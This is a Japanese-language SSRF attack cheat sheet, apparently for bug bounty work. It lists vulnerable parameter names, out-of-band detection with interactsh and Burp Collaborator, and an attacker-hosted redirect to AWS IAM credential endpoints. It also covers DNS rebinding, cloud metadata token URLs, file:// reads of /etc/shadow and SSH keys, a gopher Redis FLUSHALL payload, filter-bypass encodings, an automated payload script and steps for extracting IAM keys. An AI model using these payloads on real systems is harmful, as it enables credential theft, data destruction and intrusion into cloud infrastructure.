# SSRF (Server-Side Request Forgery) 攻撃パターン

---

## 基本 SSRF

### URL パラメータ

SSRF が発生しやすいパラメータ名:

| パラメータ名 | 典型的な用途 | SSRF リスク |
|------------|------------|------------|
| `url` | 外部URL取得 | 高 |
| `callback` | Webhook コールバック | 高 |
| `redirect` | リダイレクト先 | 高 |
| `webhook` | Webhook 送信先 | 高 |
| `image_url` | 画像取得 | 高 |
| `export` | エクスポート先 | 中〜高 |
| `proxy` | プロキシ経由アクセス | 高 |
| `fetch` | データ取得 | 高 |
| `target` | ターゲットURL | 高 |
| `source` | ソースURL | 中 |
| `link` | リンク先 | 中 |
| `uri` | URI 指定 | 高 |
| `path` | パス指定 | 中 |
| `dest` | 送信先 | 中〜高 |
| `next` | 次のURL | 中 |
| `host` | ホスト指定 | 高 |
| `site` | サイト指定 | 中 |
| `html` | HTML取得 | 中 |
| `page` | ページURL | 中 |
| `domain` | ドメイン指定 | 中〜高 |
| `open` | 開くURL | 中 |
| `ref` | 参照URL | 低〜中 |
| `feed` | フィードURL | 高 |
| `document` | ドキュメントURL | 高 |
| `file` | ファイルURL | 高 |
| `api_url` | API エンドポイント | 高 |

---

## Blind SSRF

DNS または HTTP コールバックでのみ検出可能な SSRF。

### interactsh を使った OOB 検出

```bash
# interactsh でリスナー起動
interactsh-client -server oast.pro -token $INTERACTSH_TOKEN

# 取得した OOB ホスト (例: abc123.oast.pro) をペイロードに使用
OOB_HOST="abc123.oast.pro"

# テストリクエスト
curl -s -X POST "https://target.com/api/webhook" \
  -H "Content-Type: application/json" \
  -d "{\"url\": \"http://$OOB_HOST/ssrf-test\"}"

# interactsh のログで DNS/HTTP コールバックを確認
```

### Burp Collaborator を使った OOB 検出

```bash
# Burp Suite Pro の Collaborator からペイロードを生成
BURP_HOST="xxxxx.burpcollaborator.net"

# ペイロード例
curl -s "https://target.com/api/fetch?url=http://$BURP_HOST/"
```

---

## Redirect SSRF

HTTP リダイレクトを利用して内部アドレスにアクセスする。

### セットアップ

```bash
# 攻撃者サーバ (example-attacker.com) に以下を配置
# redirect.php
<?php
header("Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/");
exit;
?>
```

### テスト

```bash
# ターゲットが攻撃者サーバにリクエストを送り、リダイレクトに従う場合
curl -s "https://target.com/api/fetch?url=http://example-attacker.com/redirect.php"
```

---

## DNS Rebinding

DNS の TTL を短くして IP を差し替える攻撃。

```
1. attacker.com の DNS → 正規の外部IP (最初のチェックをパス)
2. TTL 経過後 → 内部IP (169.254.169.254 等) に変更
3. ターゲットが再度 DNS 解決 → 内部IPを参照してしまう
```

### DNS Rebinding サービス

- https://lock.cmpxchg8b.com/rebinder.html
- https://rbndr.us/

---

## クラウドメタデータエンドポイント

### AWS EC2 Instance Metadata Service (IMDS)

```bash
# IMDSv1 (Legacy)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-keys/
http://169.254.169.254/latest/user-data

# IMDSv2 (トークン必要)
# Step 1: トークン取得
curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"

# Step 2: メタデータ取得 (トークン付き)
curl -H "X-aws-ec2-metadata-token: <TOKEN>" \
  "http://169.254.169.254/latest/meta-data/"
```

### GCP Compute Engine Metadata

```bash
# Metadata-Flavor: Google ヘッダーが必要
# (SSRF でヘッダーを追加できない場合は v1beta1 を試す)

# v1 (ヘッダー必要)
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/"
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/project/project-id"

# v1beta1 (ヘッダー不要 - 非推奨だがまだ有効な場合あり)
curl "http://metadata.google.internal/computeMetadata/v1beta1/instance/"
curl "http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token"

# 169.254.169.254 でもアクセス可能
curl -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/"
```

### Azure Instance Metadata Service

```bash
# Metadata: true ヘッダーが必要

curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01" | jq .

# アクセストークン取得
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | jq .

# 利用可能な情報
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01
http://169.254.169.254/metadata/instance/network?api-version=2021-02-01
http://169.254.169.254/metadata/attested/document?api-version=2021-02-01
```

### DigitalOcean Droplet Metadata

```bash
# ヘッダー不要
curl "http://169.254.169.254/metadata/v1/"
curl "http://169.254.169.254/metadata/v1/id"
curl "http://169.254.169.254/metadata/v1/hostname"
curl "http://169.254.169.254/metadata/v1/user-data"
curl "http://169.254.169.254/metadata/v1/vendor-data"
```

---

## プロトコルスキーム

```bash
# ファイル読み込み
file:///etc/passwd
file:///etc/shadow
file:///proc/self/environ
file:///app/config/database.yml
file:///root/.ssh/id_rsa

# Gopher (HTTP リクエストを任意に構築)
gopher://127.0.0.1:6379/_FLUSHALL%0d%0a  # Redis
gopher://127.0.0.1:25/EHLO%20localhost   # SMTP

# Dict (ポートスキャン)
dict://127.0.0.1:6379/info               # Redis info

# FTP
ftp://127.0.0.1:21/

# LDAP
ldap://127.0.0.1:389/
```

---

## バイパス手法

### 短縮URL

```bash
# 短縮URLサービスで内部IPに向けた短縮URLを作成
# tinyurl.com, bit.ly など

# または自作リダイレクター
http://attacker.com/redirect?to=http://169.254.169.254/
```

### IPアドレス形式変換

```bash
# 127.0.0.1 の変換例
0x7f000001        # 16進数
2130706433        # 10進数
0177.0.0.1        # 8進数
0177.0x0.0.1      # 混在
127.0.1           # 省略形
127.1             # さらに省略
[::1]             # IPv6 localhost
[0:0:0:0:0:ffff:127.0.0.1]  # IPv4-mapped IPv6

# 169.254.169.254 の変換例
0xa9fea9fe        # 16進数
2852039166        # 10進数
0251.0376.0251.0376  # 8進数
```

### DNS Rebinding ペイロード

```
# 攻撃者ドメインで169.254.169.254を返す設定
# *.rbndr.us サービス: <hex-ip>.rbndr.us でリダイレクト
a9fea9fe.rbndr.us  # 169.254.169.254 に解決
```

### フィルターバイパス

```bash
# URLエンコード
http://169.254.169.254%2Flatest%2Fmeta-data%2F

# 二重エンコード
http://169.254.169.254%252Flatest%252Fmeta-data%252F

# 大文字小文字混在
HTTP://169.254.169.254/latest/meta-data/

# スキーマ省略
//169.254.169.254/latest/meta-data/

# 認証情報付き (フィルターが@前を見る場合)
http://attacker.com@169.254.169.254/latest/meta-data/
http://169.254.169.254@attacker.com/  # 逆も試す
```

---

## 検出ロジック

### パラメータ発見チェック

```bash
# エンドポイントから URL/callback/webhook 系パラメータを抽出
grep -E '(url|callback|webhook|redirect|image_url|export|proxy|fetch|target|source|uri|dest|next|host|feed|document|api_url)=' \
  workspace/programs/<domain>/endpoints.txt

# JavaScript から URL パラメータを抽出
grep -rE '"(url|callback|webhook|redirect|image_url|export|proxy)"' \
  workspace/programs/<domain>/js_files/
```

### 自動検出スクリプト

```bash
#!/bin/bash
# ssrf_check.sh

TARGET_URL="$1"
PARAM_NAME="$2"
OOB_HOST="$3"

# 各テストペイロードを試行
PAYLOADS=(
  "http://$OOB_HOST/ssrf-basic"
  "http://169.254.169.254/latest/meta-data/"
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  "http://metadata.google.internal/computeMetadata/v1/"
  "file:///etc/passwd"
  "http://0x7f000001/"
  "http://2130706433/"
)

for PAYLOAD in "${PAYLOADS[@]}"; do
  RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" \
    "${TARGET_URL}?${PARAM_NAME}=${PAYLOAD}")
  echo "[*] Payload: $PAYLOAD → HTTP $RESPONSE"
  sleep 1
done
```

---

## テスト手順テンプレート

```bash
# Step 1: OOB リスナー起動
interactsh-client -server oast.pro &
OOB_HOST=$(interactsh-client -get-server 2>/dev/null)

# Step 2: 基本 SSRF テスト (OOB)
curl -s "https://target.com/api/webhook?url=http://$OOB_HOST/test"

# Step 3: OOB コールバック確認
# interactsh のログを確認

# Step 4: 直接アクセステスト (確認済みSSRFに対して)
curl -s "https://target.com/api/webhook?url=http://169.254.169.254/latest/meta-data/"

# Step 5: クラウドメタデータ読み取り
curl -s "https://target.com/api/webhook?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# Step 6: 認証情報の取得確認
# レスポンスに AccessKeyId, SecretAccessKey が含まれるか確認
```

---

## 報奨金レンジ

| 影響範囲 | 深さ | 想定報奨金 |
|---------|------|-----------|
| Blind SSRF (OOBのみ) | DNS コールバック | $500 - $1,000 |
| 内部サービスへのアクセス | Redis, SMTP 等 | $1,000 - $3,000 |
| クラウドメタデータ読み取り | 認証情報なし | $2,000 - $5,000 |
| IAM 認証情報の取得 | AWS/GCP/Azure | $5,000 - $15,000 |
| RCE チェーン (SSRF → RCE) | 完全なサーバー制御 | $10,000 - $25,000 |

**内部アクセスの深さによって報奨金は大きく変わる。**
- Blind SSRF のみ → P3/Medium
- クラウドメタデータ → P2/High
- IAM 認証情報 → P1/Critical
- RCE チェーン → P1/Critical + ボーナス可能性
